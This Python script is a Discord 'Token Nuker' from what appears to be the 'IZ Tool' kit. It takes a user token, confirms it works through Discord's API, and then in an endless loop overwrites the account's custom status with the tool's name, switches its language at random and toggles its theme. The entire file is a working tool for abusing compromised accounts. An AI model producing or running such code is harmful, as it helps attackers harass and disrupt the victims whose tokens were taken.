import os
import requests
import random
import time
from itertools import cycle
from rgbprint import gradient_print

menu = r"""
          ______      __                 _   __      __            
         /_  __/___  / /_____  ____     / | / /_  __/ /_____  _____
          / / / __ \/ //_/ _ \/ __ \   /  |/ / / / / //_/ _ \/ ___/
         / / / /_/ / ,< /  __/ / / /  / /|  / /_/ / ,< /  __/ /    
        /_/  \____/_/|_|\___/_/ /_/  /_/ |_/\__,_/_/|_|\___/_/     
                                                           
"""
menu2 = """
[0] Back to main
[1] Token Nuker
"""

def show_menu():
    gradient_print(menu, menu2, start_color=(0,0,0), end_color=(255,255,255))

def token_nuker(token):
    headers = {'Authorization': token, 'Content-Type': 'application/json'}
    response = requests.get('https://discord.com/api/v8/users/@me', headers=headers)
    if response.status_code != 200:
        gradient_print("[!] Invalid Token", start_color=(139,0,0), end_color=(255,102,102))
        return

    default_status = f"Izyxz Tools >>"
    modes = cycle(["light", "dark"])

    while True:
        CustomStatus_default = {"custom_status": {"text": default_status}}
        try:
            requests.patch("https://discord.com/api/v9/users/@me/settings", headers=headers, json=CustomStatus_default)
            gradient_print(f"[!] Status Changed to {default_status}", start_color=(128,128,128), end_color=(255,255,255))
        except Exception as e:
            gradient_print(f"[!] Error: {e}", start_color=(139,0,0), end_color=(255,102,102))


        for _ in range(5):
            try:
                random_language = random.choice(['ja', 'zh-TW', 'ko', 'zh-CN', 'th', 'uk', 'ru', 'el', 'cs'])
                setting = {'locale': random_language}
                requests.patch("https://discord.com/api/v7/users/@me/settings", headers=headers, json=setting)
                gradient_print(f"[!] Language Changed to {random_language}", start_color=(128,128,128), end_color=(255,255,255))
            except Exception as e:
                gradient_print(f"[!] Error: {e}", start_color=(139,0,0), end_color=(255,102,102))
        
            try:
                theme = next(modes)
                setting = {'theme': theme}
                requests.patch("https://discord.com/api/v8/users/@me/settings", headers=headers, json=setting)
                gradient_print(f"[!] Theme Changed to {theme}", start_color=(128,128,128), end_color=(255,255,255))
            except Exception as e:
                gradient_print(f"[!] Error: {e}", start_color=(139,0,0), end_color=(255,102,102))
            time.sleep(0.5)

def main():
    while True:
        os.system('cls' if os.name == 'nt' else 'clear')
        show_menu()
        try:
            gradient_print("┌───( User@IZTool )─/Main ]", start_color=(128, 128, 128), end_color=(255, 255, 255),)
            choice = int(input("└─ $"))
            if choice == 0:
                os.system('python IZ_Tool.py')
                break
            elif choice == 1:
                os.system('cls' if os.name == 'nt' else 'clear')
                gradient_print(menu, start_color=(128,128,128), end_color=(255,255,255))
                token_discord = input('\033[31mToken >> \033[0m')
                token_nuker(token_discord)
            else:
                print("\033[31m[!] > Invalid choice < [!]\033[0m")
        except ValueError:
                print("\033[31m[!] Please enter a valid number\033[0m")
        input("\nPress Enter to return to the main menu...\033[0m")

if __name__ == "__main__":
    main()
